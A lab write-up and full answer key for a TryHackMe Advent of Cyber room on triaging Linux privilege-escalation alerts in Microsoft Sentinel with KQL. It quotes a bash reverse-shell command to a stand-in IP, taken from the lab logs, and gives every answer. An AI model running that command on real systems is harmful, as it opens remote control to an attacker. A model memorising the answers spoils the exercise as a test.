# SOC Alert Triaging - Tinsel Triage

![49 SOC Alert Triaging - Tinsel Triage](../assets/azuresentinel-aoc2025-a7d3h9k0p2.jpg)

- **Room:** https://tryhackme.com/room/azuresentinel-aoc2025-a7d3h9k0p2
- **Difficulty:** Medium (per one walkthrough's room listing; another walkthrough calls the event level "beginner" — see note below)
- **Duration:** Not stated on the room page
- **Type:** Advent of Cyber 2025 — Day 10: SOC / Blue Team cloud-SIEM lab — investigate and triage alerts through Microsoft Sentinel
- **Creator:** Not stated on the room page
- **Official description:** "Investigate and triage alerts through Microsoft Sentinel."

## Learning objectives

- Understand the importance of alert triage and prioritisation
- Explore Microsoft Sentinel to review and analyse alerts
- Correlate logs to identify real activities and determine alert verdicts

## Tools used

Microsoft Azure portal, Microsoft Sentinel (Incidents, Logs, Analytics), KQL, and the `Syslog_CL` custom log table. No AttackBox or VM to deploy — the work is done in a shared Azure tenant via Microsoft Sentinel (workspace `law-aoc2025`), using TryHackMe-supplied Temporary Access Pass (TAP) accounts.

## Diagrams

### Triage first, dig second — the four dimensions

```mermaid
flowchart TD
    A[Alert fires] --> B{Triage: four dimensions}
    B --> C[Severity — how bad?]
    B --> D[Time — when? timestamp,\nfrequency]
    B --> E[Context — where in the\nattack lifecycle?]
    B --> F[Impact — who / what\nis affected?]
    C --> G[Prioritise]
    D --> G
    E --> G
    F --> G
    G --> H[Deep-dive: investigate →\ncheck logs → correlate →\nbuild timeline → decide →\ndocument]
```

*Diagram: high alert volume does not equal high risk — severity, time, context, and impact decide what deserves attention. Diagram created for this writeup.*

### One intrusion, many alerts — the attacker sequence

```mermaid
flowchart LR
    A[Root SSH login\nfrom external IP\ninitial access] --> B[SUID discovery\npriv-esc recon]
    B --> C[/etc/shadow backup\n+ users added to sudoers\nprivilege escalation]
    C --> D[Kernel module\nmalicious_mod.ko\npersistence]
    D --> E[Reverse shell\n/bin/bash -i >& /dev/tcp/...\ncommand & control]
```

*Diagram: alerts sharing the same host, user, or IP are usually stages of one intrusion, not isolated events. Diagram created for this writeup.*

## Methodology

### 1. Introduction — sign in to Azure

Sign in at `portal.azure.com` with one of the TAP accounts listed in the room (continent-based, e.g. `usr-aoc25-eu@tryhackme.onmicrosoft.com`; if an account is locked, pick another). Note: the room has been updated since December 2025 — the note on the official page now says the content deployment scope has changed since the videos were recorded, and you no longer have to deploy a lab as part of the setup; the questions can still be answered by watching the embedded video. Older walkthroughs still describe the old Cloud Details → Join Lab → Deploy Lab → Deploy Rules flow — that flow is now obsolete. The room embeds a YouTube walkthrough video.

**Answer — "I have successfully signed into the Azure portal, and I'm now ready to explore Azure!": No answer needed — checkbox.**

### 2. Alert Triaging Primer — theory

Theory only. The four triage dimensions: **Severity** (how bad?), **Time** (when? timestamp and frequency), **Context** (where in the attack lifecycle? recon → persistence → exfiltration), **Impact** (who or what is affected?). Then the six-step deep-dive: investigate the alert in detail → check related logs → correlate multiple alerts → build context and a timeline → decide the next action (escalate, investigate, or close as a false positive) → document findings.

**Answer — "Let's proceed to the action!": No answer needed — checkbox.**

### 3. Environment Review — the custom logs

Azure Portal → search Microsoft Sentinel → open the Sentinel instance → **Logs** tab → select the custom table **Syslog_CL** and run it (widen the time range if it returns nothing — logs may take minutes to ingest).

**Answer — "I have now reviewed the custom logs.": No answer needed — checkbox.**

### 4. Investigation Proper — the incidents

Sentinel → **Threat management → Incidents** (set a custom / last-30-days date range; refresh if empty). The room text says there are eight open incidents — four High, four Medium — and to start with High severity. Open **Linux PrivEsc – Kernel Module Insertion** (3 events, 3 entities, Privilege Escalation tactic) → **View full details** for the Incident Timeline and Similar Incidents. Related alerts sharing the same host, user, or IP are stages of one intrusion: Root SSH Login from External IP (initial access) → SUID Discovery (priv-esc recon) → Kernel Module Insertion (persistence). Answer the three questions from the incident detail panels: the entity count on the Polkit alert, the severity on the Sudo Shadow Access alert, and the account count on the User Added to Sudo Group alert (use the full-details view / in-page find — one walkthrough reports the investigation graph does not give the right number).

**Answer — "How many entities are affected by the Linux PrivEsc - Polkit Exploit Attempt alert?": `10`**

**Answer — "What is the severity of the Linux PrivEsc - Sudo Shadow Access alert?": `High`**

**Answer — "How many accounts were added to the sudoers group in the Linux PrivEsc - User Added to Sudo Group alert?": `4`**

### 5. Diving Deeper Into Logs — KQL proves it

From an alert's full-details view, **Events** under **Evidence** shows the kernel module name and install time per host. For raw logs, switch the Logs view from Simple mode to **KQL mode** and run the room's query, swapping the host as needed:

```kql
set query_now = datetime(2025-10-30T05:09:25.9886229Z);
Syslog_CL
| where host_s == 'app-02'
| project _timestamp_t, host_s, Message
```

For app-02 this surfaces the attacker sequence: `cp` backing up `/etc/shadow` → user **Alice** added to sudoers → **backupuser** modified by root → `malicious_mod.ko` inserted → successful SSH as root. Repeat with `host_s == 'websrv-01'`, `'storage-01'`, `'app-01'` and search the `Message` column for `kernel`, `ops`, `sudo`, `ssh` to answer the five Task 5 questions.

**Answer — "What is the name of the kernel module installed in websrv-01?": `malicious_mod.ko`**

**Answer — "What is the unusual command executed within websrv-01 by the ops user?": `/bin/bash -i >& /dev/tcp/198.51.100.22/4444 0>&1`**

**Answer — "What is the source IP address of the first successful SSH login to storage-01?": `172.16.0.12`**

**Answer — "What is the external source IP that successfully logged in as root to app-01?": `203.0.113.45`**

**Answer — "Aside from the backup user, what is the name of the user added to the sudoers group inside app-01?": `deploy`**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | I have successfully signed into the Azure portal, and I'm now ready to explore Azure! | No answer needed — checkbox |
| 2 | Let's proceed to the action! | No answer needed — checkbox |
| 3 | I have now reviewed the custom logs. | No answer needed — checkbox |
| 4 | How many entities are affected by the **Linux PrivEsc - Polkit Exploit Attempt** alert? | `10` |
| 4 | What is the severity of the **Linux PrivEsc - Sudo Shadow Access** alert? | `High` |
| 4 | How many accounts were added to the sudoers group in the **Linux PrivEsc - User Added to Sudo Group** alert? | `4` |
| 5 | What is the name of the kernel module installed in websrv-01? | `malicious_mod.ko` |
| 5 | What is the unusual command executed within websrv-01 by the ops user? | `/bin/bash -i >& /dev/tcp/198.51.100.22/4444 0>&1` |
| 5 | What is the source IP address of the first successful SSH login to storage-01? | `172.16.0.12` |
| 5 | What is the external source IP that successfully logged in as root to app-01? | `203.0.113.45` |
| 5 | Aside from the backup user, what is the name of the user added to the sudoers group inside app-01? | `deploy` |

Note: 11 questions (5 tasks) — 8 scored plus 3 checkboxes. Every question above is taken verbatim from the official room page (fetched 7 Dec 2026). All 8 scored answers agree across at least two independent walkthroughs; none rests on a single source. Caveats: (1) Difficulty "Medium" comes from one walkthrough's room listing while another calls the event level "beginner" — the official page's text fetch does not expose the difficulty badge, so treat "Medium" as the best-sourced value, not a confirmed one. No duration is stated anywhere found, so none is printed. (2) The Task 4 counts (`10` entities, `4` accounts) are read from a live lab instance — the official room warns incident numbers "might differ in your lab environment", so re-check them in the lab if they ever fail; the values should hold for the shared AoC dataset. (3) The room content changed after Dec 2025 — Task 1 is now the Azure sign-in checkbox (not the old "deployed the lab" wording) and Task 3 is now "I have now reviewed the custom logs"; use the current official wording above, not older walkthroughs'. (4) The lab IPs `203.0.113.45` (TEST-NET-3) and `198.51.100.22` (TEST-NET-2) are deliberately fake/lab ranges — expected, not a red flag. (5) There is no flag / `THM{}` value in this room; the scored answers are the values in the table above. This room is NOT "SOC L1 Alert Triage" (`/room/socl1alerttriage`) or "SOC L2 Alert Triage" — do not mix in those rooms' answers.

## Key takeaways

- Triage first, dig second: severity, time, context, and impact decide what deserves attention — high alert volume does not equal high risk.
- Alerts sharing entities (same host, user, or IP) are usually stages of one intrusion, not isolated events: initial SSH access → SUID recon → shadow backup / sudo changes → kernel-module persistence → reverse shell.
- Logs are the final source of truth: the incident view points at the story, KQL proves it.
- A coherent, ordered attacker sequence (shadow backup, sudoers change, kernel module, root SSH) is the difference between a true positive and noise; document it and escalate.

## Sources

- Official room: https://tryhackme.com/room/azuresentinel-aoc2025-a7d3h9k0p2
